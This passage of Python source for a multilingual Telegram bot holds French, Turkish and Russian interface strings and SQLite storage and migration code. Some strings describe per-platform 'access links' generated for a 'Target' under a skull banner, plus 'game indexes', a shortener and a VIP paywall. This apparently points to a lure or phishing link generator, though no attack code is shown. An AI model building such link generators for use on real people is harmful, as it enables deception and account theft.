        "post_edit_mode": "✏️ Mode édition",
        "post_ask_new_caption": "✏️ Envoyez le <b>nouveau texte</b> :",
        "post_ask_new_photo": "🖼️ Envoyez la <b>nouvelle photo</b> (ou lien d'image) :",
        "post_ask_new_link": "🔗 Envoyez le <b>nouveau lien</b> :",
        "post_btn_open_link": "🔗 Ouvrir le lien",
        "post_btn_edit_txt": "✏️ Modifier texte",
        "post_btn_edit_img": "🖼️ Modifier photo",
        "post_btn_edit_lnk": "🔗 Modifier lien",
        "post_btn_export": "📋 Version prête à copier",
        "post_btn_update_save": "💾 Mettre à jour",
        "post_btn_delete": "🗑️ Supprimer",
        "post_btn_save": "💾 Enregistrer le post",
        "post_btn_saved_list": "📂 Posts enregistrés",
        "link_gen_title": "💀 <b>[ 𝗟𝗜𝗡𝗞 // 𝗚𝗘𝗡𝗘𝗥𝗔𝗧𝗘𝗗 ]</b>",
        "link_target_lbl": "Cible",
        "link_shorten_hint": "<i>Vous pouvez raccourcir le lien via le bouton (✂️ Raccourcir liens) ci-dessous.</i>",
        "link_open_btn": "📋 Ouvrir le lien",
        "short_loading": "⏳ Raccourcissement en cours...",
        "short_failed_use_direct": "⚠️ Impossible de raccourcir le lien. Utilisez le lien direct :\n🔗 <code>{link}</code>",
        "short_rem_today": "\n<i>Restant aujourd'hui : {rem}/{limit}</i>",
        "short_done": "✂️ <b>Lien raccourci :</b>\n\n🔗 <code>{short}</code>",
        "short_open_btn": "📋 Ouvrir le lien court",
        "short_failed": "⚠️ Impossible de raccourcir le lien pour le moment.",
        "short_invalid_url": "⚠️ Envoyez une URL valide commençant par http ou https.",
        "short_ask_url": "✂️ <b>Raccourcir des liens</b>\n\nEnvoyez le lien à raccourcir :",
        "logo_pick_hdr": "🖼️ <b>Choisissez un index pour changer son image :</b>",
        "logo_set_hdr": "🖼️ <b>Changer l'image de {name}</b>\n\nEnvoyez la photo ou son lien.",
        "vip_sub_msg": "<b>🔱 [ Abonnement & Activation VIP ] 🔱</b>\n\n<b>💎 Choisissez un moyen de paiement ci-dessous :</b>",
        "vip_locked_msg": "<b>🔒 [ Fonctionnalité VIP verrouillée ] 🔒</b>\n\n<b>♠ Fonctionnalité : {feature}</b>\n\n<b>💎 Choisissez un moyen de paiement ci-dessous :</b>",
        "vip_pay_msg": "<b>🔱 [ {lbl} ] 🔱</b>\n\n<b>📌 Moyen : {title}</b>\n<b>📝 Détails :</b> {details}",
        "bot_not_avail_cb": "⛔ Bot indisponible actuellement. Envoyez اشتراك ou مدفوع.",
        "bot_locked_lbl": "verrouillé en urgence",
        "bot_maint_lbl": "en maintenance",
        "bot_not_avail_msg": "<b>⚠️ Désolé, le bot est {lbl}.</b>\n<b>🔱 Demandez ou activez VIP via le bouton ci-dessous ou envoyez <code>اشتراك</code> ou <code>مدفوع</code>.</b>",
        "vip_toggle_open": "🔓 <b>Toutes les fonctionnalités VIP débloquées ✅</b>",
        "vip_toggle_lock": "🔒 <b>Toutes les fonctionnalités VIP verrouillées ⛔</b>",
        "feat_save_more_posts": "Enregistrer plus de {limit} posts",
        "feat_save_extra_posts": "Enregistrer plus de {limit} posts",
        "feat_unlimited_short": "Raccourcissement illimité (limite {limit}/jour atteinte)",
        "feat_change_index_logos": "Changer les images des index",
        "feat_change_logos": "Changer images et logos",
        "feat_vip_all_ctrl": "Contrôle global des options VIP",
        "feat_platform_prefix": "Plateforme {name}",
        "force_sub_hdr": "<b>📢 Abonnement obligatoire</b>\n\nRejoignez les canaux requis puis cliquez sur vérifier 👇",
        "force_sub_btn_check": "✅ J'ai rejoint",
        "force_sub_not_done": "⚠️ Vous n'avez pas encore rejoint tous les canaux requis.",
        "force_sub_done": "✅ Abonnement vérifié !",
    },
    "tr": {
        "choose_lang": (
            "<b>🌐 اختر لغة البوت قبل البدء / Choose the bot language</b>\n\n"
            "Aşağıdaki butonlardan dilinizi seçin 👇"
        ),
        "lang_saved": "✅ Bot dili ayarlandı: <b>{lang_label}</b>",
        "welcome_title": "🃏 Hoş Geldin DOSTUM 🃏",
        "name_lbl": "İsim",
        "user_lbl": "Kullanıcı adı",
        "pick_menu": "♠ Aşağıdaki menüden seçin 👇",
        "platforms_btn": "🌐 Erişim Bağlantıları 📵",
        "indexes_btn": "🎮 Oyun İndeksleri",
        "post_maker_btn": "📝 Gönderi Oluşturucu",
        "shorten_btn": "✂️ Bağlantı Kısalt",
        "change_logo_btn": "🖼️ İndeks Logosu Değiştir",
        "back_btn": "⬅️ Geri",
        "dev_btn": "👨🏻‍🔧 Geliştiriciyle İletişim",
        "vip_btn": "🔱 VIP İste veya Aktifleştir 🔱",
        "platforms_hdr": "🌐 <b>Erişim Bağlantıları 📵</b>\n\nBağlantı oluşturmak için bir platform seçin 👇",
        "indexes_hdr": "🎮 <b>Oyun İndeksleri</b>\n\nAşağıdaki butonlardan bir indeks seçin 👇",
        "post_hdr": "📝 <b>Gönderi Oluşturucu</b>\n\n<b>Görsel + metin + bağlantıyı</b> birleştirip kaydedin.",
        "free_notice": "<b>⚠️ Bu ücretsiz sürümdür ve özellikleri sınırlıdır. VIP için اشتراك veya مدفوع yazın.</b>",
        "vip_limit_posts": "🔱 VIP Planı: <b>Sınırsız</b>",
        "free_limit_posts": "🆓 Ücretsiz sınır: <b>{count}/{limit}</b> kayıtlı gönderi",
        "post_new_btn": "➕ Yeni Gönderi",
        "post_saved_btn": "📂 Kayıtlı Gönderiler",
        "post_skip_btn": "⏭️ Bu Adımı Atla",
        "post_cancel_btn": "❌ İptal Et",
        "post_cancelled": "❌ İşlem iptal edildi.",
        "post_choose_ch": "📝 <b>Yeni Gönderi Oluştur</b>\n\n1️⃣ Hedef platformu seçin 👇",
        "post_ch_selected": "✅ Seçildi: <b>{ch}</b>\n\n2️⃣ Gönderi <b>görselini</b> (veya görsel bağlantısını) gönderin veya <b>⏭️ Bu Adımı Atla</b> butonuna basın:",
        "post_photo_need_url": "⚠️ Doğrudan görsel veya http ile başlayan bağlantı gönderin ya da <b>⏭️ Bu Adımı Atla</b> butonuna basın.",
        "post_photo_ok": "✅ Görsel alındı!\n\n3️⃣ Şimdi <b>gönderi metnini</b> gönderin (veya Atla):",
        "post_ask_caption": "3️⃣ Şimdi <b>gönderi metnini</b> gönderin (veya Atla):",
        "post_ask_link": "4️⃣ Gönderiye eklenecek <b>bağlantıyı</b> gönderin (veya Atla):",
        "post_merged_ok": "✅ Gönderi hazırlandı!",
        "post_photo_updated": "✅ Görsel güncellendi!",
        "post_text_updated": "✅ Metin güncellendi!",
        "post_link_updated": "✅ Bağlantı güncellendi!",
        "post_empty_list": "📂 <b>Kayıtlı Gönderiler</b>\n\nHenüz kayıtlı gönderiniz yok.",
        "post_list_hdr": "📂 <b>Kayıtlı Gönderiler ({count})</b>\n\nBir gönderi seçin 👇",
        "post_no_title": "Başlıksız gönderi",
        "post_no_content": "İçerik yok",
        "post_platform_lbl": "Platform",
        "post_status_lbl": "Durum",
        "post_saved_st": "✅ Kayıtlı",
        "post_draft_st": "📝 Taslak",
        "post_saved_toast": "💾 Gönderi kaydedildi!",
        "post_saved_note": "💾 <b>Gönderi kaydedildi!</b>",
        "post_deleted_msg": "🗑️ Gönderi silindi.",
        "post_deleted_toast": "🗑️ Silindi",
        "post_not_found": "⚠️ Gönderi bulunamadı.",
        "post_session_expired": "⚠️ Oturum doldu.",
        "post_open_from_saved": "⚠️ Önce kayıtlı gönderilerden açın.",
        "post_opened_toast": "📄 Açıldı",
        "post_ready_copy": "📋 Kopyalamaya hazır",
        "post_edit_mode": "✏️ Düzenleme modu",
        "post_ask_new_caption": "✏️ <b>Yeni metni</b> gönderin:",
        "post_ask_new_photo": "🖼️ <b>Yeni görseli</b> (veya bağlantıyı) gönderin:",
        "post_ask_new_link": "🔗 <b>Yeni bağlantıyı</b> gönderin:",
        "post_btn_open_link": "🔗 Bağlantıyı Aç",
        "post_btn_edit_txt": "✏️ Metni Düzenle",
        "post_btn_edit_img": "🖼️ Görseli Düzenle",
        "post_btn_edit_lnk": "🔗 Bağlantıyı Düzenle",
        "post_btn_export": "📋 Kopyalanabilir Sürüm",
        "post_btn_update_save": "💾 Kaydı Güncelle",
        "post_btn_delete": "🗑️ Sil",
        "post_btn_save": "💾 Gönderiyi Kaydet",
        "post_btn_saved_list": "📂 Kayıtlı Gönderiler",
        "link_gen_title": "💀 <b>[ 𝗟𝗜𝗡𝗞 // 𝗚𝗘𝗡𝗘𝗥𝗔𝗧𝗘𝗗 ]</b>",
        "link_target_lbl": "Hedef",
        "link_shorten_hint": "<i>Aşağıdaki (✂️ Bağlantı Kısalt) butonuyla bağlantıyı kısaltabilirsiniz.</i>",
        "link_open_btn": "📋 Bağlantıyı Aç",
        "short_loading": "⏳ Bağlantı kısaltılıyor...",
        "short_failed_use_direct": "⚠️ Bağlantı şu an kısaltılamadı. Doğrudan bağlantıyı kullanın:\n🔗 <code>{link}</code>",
        "short_rem_today": "\n<i>Bugün kalan: {rem}/{limit}</i>",
        "short_done": "✂️ <b>Bağlantı kısaltıldı:</b>\n\n🔗 <code>{short}</code>",
        "short_open_btn": "📋 Kısa Bağlantıyı Aç",
        "short_failed": "⚠️ Bağlantı şu an kısaltılamadı.",
        "short_invalid_url": "⚠️ http veya https ile başlayan geçerli bir bağlantı gönderin.",
        "short_ask_url": "✂️ <b>Bağlantı Kısalt</b>\n\nKısaltmak istediğiniz bağlantıyı gönderin:",
        "logo_pick_hdr": "🖼️ <b>Görselini değiştirmek için indeks seçin:</b>",
        "logo_set_hdr": "🖼️ <b>{name} görselini değiştir</b>\n\nGörseli veya bağlantısını gönderin.",
        "vip_sub_msg": "<b>🔱 [ VIP Abonelik & Aktivasyon ] 🔱</b>\n\n<b>💎 Ödeme yöntemi seçin:</b>",
        "vip_locked_msg": "<b>🔒 [ VIP Özelliği Kilitli ] 🔒</b>\n\n<b>♠ Özellik: {feature}</b>\n\n<b>💎 Ödeme yöntemi seçin:</b>",
        "vip_pay_msg": "<b>🔱 [ {lbl} ] 🔱</b>\n\n<b>📌 Yöntem: {title}</b>\n<b>📝 Detaylar:</b> {details}",
        "bot_not_avail_cb": "⛔ Bot şu anda kullanılamıyor.",
        "bot_locked_lbl": "acil durum nedeniyle kilitli",
        "bot_maint_lbl": "bakımda",
        "bot_not_avail_msg": "<b>⚠️ Bot şu anda {lbl}.</b>",
        "vip_toggle_open": "🔓 <b>Tüm VIP özellikleri açıldı ✅</b>",
        "vip_toggle_lock": "🔒 <b>Tüm VIP özellikleri kilitlendi ⛔</b>",
        "feat_save_more_posts": "{limit} adetten fazla gönderi kaydetme",
        "feat_save_extra_posts": "{limit} sınırının üzerinde gönderi kaydetme",
        "feat_unlimited_short": "Sınırsız bağlantı kısaltma ({limit}/gün sınır doldu)",
        "feat_change_index_logos": "İndeks görsellerini değiştirme",
        "feat_change_logos": "Görsel ve logoları değiştirme",
        "feat_vip_all_ctrl": "Tüm VIP özelliklerini yönetme",
        "feat_platform_prefix": "{name} platformu",
        "force_sub_hdr": "<b>📢 Zorunlu Kanal Aboneliği</b>\n\nÖnce kanallara katılın ve doğrulayın 👇",
        "force_sub_btn_check": "✅ Katıldım",
        "force_sub_not_done": "⚠️ Tüm zorunlu kanallara henüz katılmadınız.",
        "force_sub_done": "✅ Abonelik doğrulandı!",
    },
    "ru": {
        "choose_lang": (
            "<b>🌐 اختر لغة البوت قبل البدء / Choose the bot language</b>\n\n"
            "Выберите язык с помощью кнопок ниже 👇"
        ),
        "lang_saved": "✅ Язык бота установлен: <b>{lang_label}</b>",
        "welcome_title": "🃏 Добро пожаловать ДРУГ 🃏",
        "name_lbl": "Имя",
        "user_lbl": "Юзернейм",
        "pick_menu": "♠ Выберите пункт меню ниже 👇",
        "platforms_btn": "🌐 Ссылки доступа 📵",
        "indexes_btn": "🎮 Индексы игр",
        "post_maker_btn": "📝 Конструктор постов",
        "shorten_btn": "✂️ Сократить ссылки",
        "change_logo_btn": "🖼️ Сменить логотип индекса",
        "back_btn": "⬅️ Назад",
        "dev_btn": "👨🏻‍🔧 Написать разработчику",
        "vip_btn": "🔱 Запросить или активировать VIP 🔱",
        "platforms_hdr": "🌐 <b>Ссылки доступа 📵</b>\n\nВыберите платформу для создания ссылки 👇",
        "indexes_hdr": "🎮 <b>Индексы игр</b>\n\nВыберите индекс на кнопках ниже 👇",
        "post_hdr": "📝 <b>Конструктор постов</b>\n\nОбъединяйте <b>фото + текст + ссылку</b> и сохраняйте посты.",
        "free_notice": "<b>⚠️ Это бесплатная версия с ограничениями. Для активации VIP напишите اشتراك или مدفوع.</b>",
        "vip_limit_posts": "🔱 VIP: <b>Без ограничений</b>",
        "free_limit_posts": "🆓 Лимит бесплатной версии: <b>{count}/{limit}</b> постов",
        "post_new_btn": "➕ Создать пост",
        "post_saved_btn": "📂 Сохранённые посты",
        "post_skip_btn": "⏭️ Пропустить шаг",
        "post_cancel_btn": "❌ Отменить",
        "post_cancelled": "❌ Действие отменено.",
        "post_choose_ch": "📝 <b>Новый пост (Фото + Текст + Ссылка)</b>\n\n1️⃣ Выберите платформу 👇",
        "post_ch_selected": "✅ Выбрано: <b>{ch}</b>\n\n2️⃣ Отправьте <b>фото</b> поста (или прямую ссылку на фото) либо нажмите <b>⏭️ Пропустить шаг</b>:",
        "post_photo_need_url": "⚠️ Отправьте фото или ссылку на http/https либо нажмите <b>⏭️ Пропустить шаг</b>.",
        "post_photo_ok": "✅ Фото получено!\n\n3️⃣ Отправьте <b>текст поста</b> (или Пропустить):",
        "post_ask_caption": "3️⃣ Отправьте <b>текст поста</b> (или Пропустить):",
        "post_ask_link": "4️⃣ Отправьте <b>ссылку</b> для поста (или Пропустить):",
        "post_merged_ok": "✅ Пост готов!",
        "post_photo_updated": "✅ Фото обновлено!",
        "post_text_updated": "✅ Текст обновлён!",
        "post_link_updated": "✅ Ссылка обновлена!",
        "post_empty_list": "📂 <b>Сохранённые посты</b>\n\nУ вас пока нет сохранённых постов.",
        "post_list_hdr": "📂 <b>Сохранённые посты ({count})</b>\n\nВыберите пост 👇",
        "post_no_title": "Пост без названия",
        "post_no_content": "Нет содержимого",
        "post_platform_lbl": "Платформа",
        "post_status_lbl": "Статус",
        "post_saved_st": "✅ Сохранён",
        "post_draft_st": "📝 Черновик",
        "post_saved_toast": "💾 Пост сохранён!",
        "post_saved_note": "💾 <b>Пост сохранён!</b>",
        "post_deleted_msg": "🗑️ Пост удалён.",
        "post_deleted_toast": "🗑️ Удалено",
        "post_not_found": "⚠️ Пост не найден.",
        "post_session_expired": "⚠️ Сессия истекла.",
        "post_open_from_saved": "⚠️ Сначала откройте пост из сохранённых.",
        "post_opened_toast": "📄 Открыто",
        "post_ready_copy": "📋 Готово к копированию",
        "post_edit_mode": "✏️ Режим редактирования",
        "post_ask_new_caption": "✏️ Отправьте <b>новый текст</b>:",
        "post_ask_new_photo": "🖼️ Отправьте <b>новое фото</b> (или ссылку):",
        "post_ask_new_link": "🔗 Отправьте <b>новую ссылку</b>:",
        "post_btn_open_link": "🔗 Открыть ссылку",
        "post_btn_edit_txt": "✏️ Изменить текст",
        "post_btn_edit_img": "🖼️ Изменить фото",
        "post_btn_edit_lnk": "🔗 Изменить ссылку",
        "post_btn_export": "📋 Версия для копирования",
        "post_btn_update_save": "💾 Обновить",
        "post_btn_delete": "🗑️ Удалить",
        "post_btn_save": "💾 Сохранить пост",
        "post_btn_saved_list": "📂 Сохранённые посты",
        "link_gen_title": "💀 <b>[ 𝗟𝗜𝗡𝗞 // 𝗚𝗘𝗡𝗘𝗥𝗔𝗧𝗘𝗗 ]</b>",
        "link_target_lbl": "Цель",
        "link_shorten_hint": "<i>Сократить ссылку можно кнопкой (✂️ Сократить ссылки) ниже.</i>",
        "link_open_btn": "📋 Открыть ссылку",
        "short_loading": "⏳ Сокращение ссылки...",
        "short_failed_use_direct": "⚠️ Не удалось сократить ссылку. Используйте прямую:\n🔗 <code>{link}</code>",
        "short_rem_today": "\n<i>Осталось сегодня: {rem}/{limit}</i>",
        "short_done": "✂️ <b>Ссылка сокращена:</b>\n\n🔗 <code>{short}</code>",
        "short_open_btn": "📋 Открыть короткую ссылку",
        "short_failed": "⚠️ Не удалось сократить ссылку сейчас.",
        "short_invalid_url": "⚠️ Отправьте корректную ссылку с http или https.",
        "short_ask_url": "✂️ <b>Сократить ссылки</b>\n\nОтправьте ссылку для сокращения:",
        "logo_pick_hdr": "🖼️ <b>Выберите индекс для смены логотипа:</b>",
        "logo_set_hdr": "🖼️ <b>Сменить логотип {name}</b>\n\nОтправьте фото или ссылку.",
        "vip_sub_msg": "<b>🔱 [ Подписка и активация VIP ] 🔱</b>\n\n<b>💎 Выберите способ оплаты:</b>",
        "vip_locked_msg": "<b>🔒 [ Функция VIP заблокирована ] 🔒</b>\n\n<b>♠ Функция: {feature}</b>\n\n<b>💎 Выберите способ оплаты:</b>",
        "vip_pay_msg": "<b>🔱 [ {lbl} ] 🔱</b>\n\n<b>📌 Способ: {title}</b>\n<b>📝 Детали:</b> {details}",
        "bot_not_avail_cb": "⛔ Бот сейчас недоступен.",
        "bot_locked_lbl": "временно закрыт",
        "bot_maint_lbl": "на техработах",
        "bot_not_avail_msg": "<b>⚠️ Бот сейчас {lbl}.</b>",
        "vip_toggle_open": "🔓 <b>Все функции VIP открыты ✅</b>",
        "vip_toggle_lock": "🔒 <b>Все функции VIP закрыты ⛔</b>",
        "feat_save_more_posts": "Сохранение более {limit} постов",
        "feat_save_extra_posts": "Сохранение постов сверх лимита {limit}",
        "feat_unlimited_short": "Безлимитное сокращение ссылок (лимит {limit}/день исчерпан)",
        "feat_change_index_logos": "Смена изображений индексов",
        "feat_change_logos": "Смена изображений и логотипов",
        "feat_vip_all_ctrl": "Управление всеми функциями VIP",
        "feat_platform_prefix": "Платформа {name}",
        "force_sub_hdr": "<b>📢 Обязательная подписка</b>\n\nПодпишитесь на каналы ниже и нажмите проверить 👇",
        "force_sub_btn_check": "✅ Я подписался",
        "force_sub_not_done": "⚠️ Вы подписались не на все обязательные каналы.",
        "force_sub_done": "✅ Подписка подтверждена!",
    },
}

BOT_MODE = "open"
PENDING_ADMIN_EDIT = {}
POST_BUILDER_STATE = {}
LAST_GENERATED_LINK = {}
AWAITING_SHORTEN_INPUT = set()
BROADCAST_LOCK = threading.Lock()
ACTIVE_BROADCASTS = {}

PRESENCE_LOCK = threading.Lock()
PRESENCE_STATE = {
    "is_online": os.environ.get("OWNER_IS_ONLINE", "0").strip().lower() in {"1", "true", "yes", "on"},
    "auto_reply_paused": False,
    "last_manual_activity_ts": 0.0,
    "last_checked_at": None,
    "last_check_source": "env/init"
}

DB_LOCK = threading.RLock()


def _read_legacy_json_file(filename: str) -> dict:
    search_paths = [
        os.path.join(DATA_DIR, filename),
        os.path.join(os.getcwd(), filename),
        os.path.join(os.path.dirname(os.path.abspath(__file__)), filename),
    ]
    seen = set()
    for path in search_paths:
        norm = os.path.abspath(path)
        if norm in seen or not os.path.exists(norm):
            continue
        seen.add(norm)
        try:
            with open(norm, "r", encoding="utf-8") as f:
                data = json.load(f)
                if isinstance(data, dict):
                    return data
        except Exception:
            pass
    return {}


def get_db_connection() -> sqlite3.Connection:
    conn = sqlite3.connect(SQLITE_DB_PATH, timeout=30.0, check_same_thread=False)
    conn.row_factory = sqlite3.Row
    return conn


def init_sqlite_storage():
    with DB_LOCK:
        with get_db_connection() as conn:
            conn.execute("PRAGMA journal_mode=WAL;")
            conn.execute("PRAGMA synchronous=NORMAL;")
            conn.execute("""
                CREATE TABLE IF NOT EXISTS users (
                    user_id TEXT PRIMARY KEY,
                    name TEXT,
                    username TEXT,
                    date TEXT
                )
            """)
            conn.execute("""
                CREATE TABLE IF NOT EXISTS vip_ids (
                    user_id TEXT PRIMARY KEY,
                    username TEXT,
                    granted_at TEXT,
                    duration_label TEXT,
                    expires_at REAL
                )
            """)
            conn.execute("""
                CREATE TABLE IF NOT EXISTS vip_usernames (
                    username_key TEXT PRIMARY KEY,
                    user_id INTEGER,
                    granted_at TEXT,
                    duration_label TEXT,
                    expires_at REAL
                )
            """)
            conn.execute("""
                CREATE TABLE IF NOT EXISTS vip_all_unlocked (
                    user_id TEXT PRIMARY KEY,
                    unlocked INTEGER NOT NULL
                )
            """)
            conn.execute("""
                CREATE TABLE IF NOT EXISTS user_languages (
                    user_id TEXT PRIMARY KEY,
                    lang_code TEXT NOT NULL
                )
            """)
            conn.execute("""
                CREATE TABLE IF NOT EXISTS vip_usage (
                    user_id TEXT PRIMARY KEY,
                    usage_date TEXT,
                    count INTEGER NOT NULL
                )
            """)
            conn.execute("""
                CREATE TABLE IF NOT EXISTS index_logos (
                    index_key TEXT PRIMARY KEY,
                    logo_url TEXT NOT NULL
                )
            """)
            conn.execute("""
                CREATE TABLE IF NOT EXISTS bot_config (
                    config_key TEXT PRIMARY KEY,
                    config_json TEXT NOT NULL
                )
            """)
            conn.execute("""
                CREATE TABLE IF NOT EXISTS saved_posts (
                    user_id TEXT PRIMARY KEY,
                    posts_json TEXT NOT NULL
                )
            """)
            conn.execute("""
                CREATE TABLE IF NOT EXISTS business_connections (
                    conn_id TEXT PRIMARY KEY,
                    info_json TEXT NOT NULL
                )
            """)
            conn.execute("""
                CREATE TABLE IF NOT EXISTS force_channels (
                    chat_ref TEXT PRIMARY KEY,
                    title TEXT NOT NULL,
                    invite_url TEXT NOT NULL,
                    added_at TEXT NOT NULL
                )
            """)
            _migrate_legacy_json_if_empty(conn)
            conn.commit()


def _migrate_legacy_json_if_empty(conn: sqlite3.Connection):
    if conn.execute("SELECT COUNT(*) FROM users").fetchone()[0] == 0:
        legacy_users = _read_legacy_json_file(USERS_FILE)
        for uid_str, info in legacy_users.items():
            if isinstance(info, dict):
                conn.execute(
                    "INSERT OR IGNORE INTO users (user_id, name, username, date) VALUES (?, ?, ?, ?)",
                    (str(uid_str), info.get("name", ""), info.get("username", "لا يوجد"), info.get("date", "")),
                )

    if conn.execute("SELECT COUNT(*) FROM vip_ids").fetchone()[0] == 0 and conn.execute("SELECT COUNT(*) FROM vip_usernames").fetchone()[0] == 0:
        legacy_vip = _read_legacy_json_file(VIP_USERS_FILE)
        for uid_str, info in (legacy_vip.get("ids") or {}).items():
            if isinstance(info, dict):
                conn.execute(
                    "INSERT OR IGNORE INTO vip_ids (user_id, username, granted_at, duration_label, expires_at) VALUES (?, ?, ?, ?, ?)",
                    (str(uid_str), info.get("username", "لا يوجد"), info.get("granted_at", ""), info.get("duration_label", "دائم"), info.get("expires_at")),
                )
        for ukey, info in (legacy_vip.get("usernames") or {}).items():
            if isinstance(info, dict):
                conn.execute(
                    "INSERT OR IGNORE INTO vip_usernames (username_key, user_id, granted_at, duration_label, expires_at) VALUES (?, ?, ?, ?, ?)",
                    (str(ukey).lower(), info.get("user_id"), info.get("granted_at", ""), info.get("duration_label", "دائم"), info.get("expires_at")),
                )
        for uid_str, flag in (legacy_vip.get("all_unlocked") or {}).items():
            conn.execute(
                "INSERT OR IGNORE INTO vip_all_unlocked (user_id, unlocked) VALUES (?, ?)",
                (str(uid_str), 1 if flag else 0),
            )

    if conn.execute("SELECT COUNT(*) FROM user_languages").fetchone()[0] == 0:
        legacy_langs = _read_legacy_json_file(USER_LANGS_FILE)
        for uid_str, lcode in legacy_langs.items():
            if lcode in SUPPORTED_LANGUAGES:
                conn.execute(
                    "INSERT OR IGNORE INTO user_languages (user_id, lang_code) VALUES (?, ?)",
                    (str(uid_str), lcode),
                )

    if conn.execute("SELECT COUNT(*) FROM vip_usage").fetchone()[0] == 0:
        legacy_usage = _read_legacy_json_file(VIP_USAGE_FILE)
        for uid_str, entry in legacy_usage.items():
            if isinstance(entry, dict):
                conn.execute(
                    "INSERT OR IGNORE INTO vip_usage (user_id, usage_date, count) VALUES (?, ?, ?)",
                    (str(uid_str), entry.get("date", ""), int(entry.get("count", 0))),
                )

    if conn.execute("SELECT COUNT(*) FROM index_logos").fetchone()[0] == 0:
        legacy_logos = _read_legacy_json_file(INDEX_LOGOS_FILE)
        for ikey, lurl in legacy_logos.items():
            if isinstance(lurl, str) and lurl.strip():
                conn.execute(
                    "INSERT OR IGNORE INTO index_logos (index_key, logo_url) VALUES (?, ?)",
                    (str(ikey), lurl.strip()),
                )

    if conn.execute("SELECT COUNT(*) FROM bot_config").fetchone()[0] == 0:
        legacy_cfg = _read_legacy_json_file(BOT_CONFIG_FILE)
        if legacy_cfg:
            conn.execute(
                "INSERT OR IGNORE INTO bot_config (config_key, config_json) VALUES (?, ?)",
                ("main", json.dumps(legacy_cfg, ensure_ascii=False)),
            )

    if conn.execute("SELECT COUNT(*) FROM saved_posts").fetchone()[0] == 0:
        legacy_posts = _read_legacy_json_file(SAVED_POSTS_FILE)
        for uid_str, plist in legacy_posts.items():
            if isinstance(plist, list):
                conn.execute(
                    "INSERT OR IGNORE INTO saved_posts (user_id, posts_json) VALUES (?, ?)",
                    (str(uid_str), json.dumps(plist, ensure_ascii=False)),
                )

    if conn.execute("SELECT COUNT(*) FROM business_connections").fetchone()[0] == 0:
        legacy_conns = _read_legacy_json_file(BUSINESS_CONNECTIONS_FILE)
        for cid, cinfo in legacy_conns.items():
            if isinstance(cinfo, dict):
                conn.execute(
                    "INSERT OR IGNORE INTO business_connections (conn_id, info_json) VALUES (?, ?)",
                    (str(cid), json.dumps(cinfo, ensure_ascii=False)),
                )


def load_json_dict(filepath):
    init_sqlite_storage()
    with DB_LOCK:
        with get_db_connection() as conn:
            if filepath == USERS_FILE:
                rows = conn.execute("SELECT user_id, name, username, date FROM users").fetchall()
                return {r["user_id"]: {"name": r["name"] or "", "username": r["username"] or "لا يوجد", "date": r["date"] or ""} for r in rows}
            if filepath == VIP_USERS_FILE:
                ids_map = {}
                for r in conn.execute("SELECT user_id, username, granted_at, duration_label, expires_at FROM vip_ids").fetchall():
                    ids_map[r["user_id"]] = {
                        "username": r["username"] or "لا يوجد",
                        "granted_at": r["granted_at"] or "",
                        "duration_label": r["duration_label"] or "دائم",
                        "expires_at": r["expires_at"],
                    }
                unames_map = {}
                for r in conn.execute("SELECT username_key, user_id, granted_at, duration_label, expires_at FROM vip_usernames").fetchall():
                    unames_map[r["username_key"]] = {
                        "user_id": r["user_id"],
                        "granted_at": r["granted_at"] or "",
                        "duration_label": r["duration_label"] or "دائم",
                        "expires_at": r["expires_at"],
                    }
                all_un = {r["user_id"]: bool(r["unlocked"]) for r in conn.execute("SELECT user_id, unlocked FROM vip_all_unlocked").fetchall()}
                return {"ids": ids_map, "usernames": unames_map, "all_unlocked": all_un}
            if filepath == USER_LANGS_FILE:
                rows = conn.execute("SELECT user_id, lang_code FROM user_languages").fetchall()
                return {r["user_id"]: r["lang_code"] for r in rows}
            if filepath == VIP_USAGE_FILE:
                rows = conn.execute("SELECT user_id, usage_date, count FROM vip_usage").fetchall()
                return {r["user_id"]: {"date": r["usage_date"] or "", "count": int(r["count"] or 0)} for r in rows}
            if filepath == INDEX_LOGOS_FILE:
                rows = conn.execute("SELECT index_key, logo_url FROM index_logos").fetchall()
                return {r["index_key"]: r["logo_url"] for r in rows}
            if filepath == BOT_CONFIG_FILE:
                row = conn.execute("SELECT config_json FROM bot_config WHERE config_key = 'main'").fetchone()
                if row and row["config_json"]:
                    try:
                        parsed = json.loads(row["config_json"])
                        return parsed if isinstance(parsed, dict) else {}
                    except Exception:
                        return {}
                return {}
            if filepath == SAVED_POSTS_FILE:
                rows = conn.execute("SELECT user_id, posts_json FROM saved_posts").fetchall()
                out = {}
                for r in rows:
                    try:
                        plist = json.loads(r["posts_json"])
                        if isinstance(plist, list):
                            out[r["user_id"]] = plist
                    except Exception:
                        pass
                return out
            if filepath == BUSINESS_CONNECTIONS_FILE:
                rows = conn.execute("SELECT conn_id, info_json FROM business_connections").fetchall()
                out = {}
                for r in rows:
                    try:
                        cinfo = json.loads(r["info_json"])
                        if isinstance(cinfo, dict):
                            out[r["conn_id"]] = cinfo
                    except Exception:
                        pass
                return out
    return {}


def save_json_dict(filepath, data):
    if not isinstance(data, dict):
        return
    init_sqlite_storage()
    with DB_LOCK:
        with get_db_connection() as conn:
            if filepath == USERS_FILE:
                conn.execute("DELETE FROM users")
                for uid_str, info in data.items():
                    if isinstance(info, dict):
                        conn.execute(
                            "INSERT INTO users (user_id, name, username, date) VALUES (?, ?, ?, ?)",
                            (str(uid_str), info.get("name", ""), info.get("username", "لا يوجد"), info.get("date", "")),
                        )
            elif filepath == VIP_USERS_FILE:
                conn.execute("DELETE FROM vip_ids")
                conn.execute("DELETE FROM vip_usernames")
                conn.execute("DELETE FROM vip_all_unlocked")
                for uid_str, info in (data.get("ids") or {}).items():
                    if isinstance(info, dict):
                        conn.execute(
                            "INSERT INTO vip_ids (user_id, username, granted_at, duration_label, expires_at) VALUES (?, ?, ?, ?, ?)",
                            (str(uid_str), info.get("username", "لا يوجد"), info.get("granted_at", ""), info.get("duration_label", "دائم"), info.get("expires_at")),
                        )
                for ukey, info in (data.get("usernames") or {}).items():
                    if isinstance(info, dict):
                        conn.execute(
                            "INSERT INTO vip_usernames (username_key, user_id, granted_at, duration_label, expires_at) VALUES (?, ?, ?, ?, ?)",
                            (str(ukey).lower(), info.get("user_id"), info.get("granted_at", ""), info.get("duration_label", "دائم"), info.get("expires_at")),
                        )
                for uid_str, flag in (data.get("all_unlocked") or {}).items():
                    conn.execute(
                        "INSERT INTO vip_all_unlocked (user_id, unlocked) VALUES (?, ?)",
                        (str(uid_str), 1 if flag else 0),
                    )
            elif filepath == USER_LANGS_FILE:
                conn.execute("DELETE FROM user_languages")
                for uid_str, lcode in data.items():
                    if lcode in SUPPORTED_LANGUAGES:
                        conn.execute(
                            "INSERT INTO user_languages (user_id, lang_code) VALUES (?, ?)",
                            (str(uid_str), lcode),
                        )
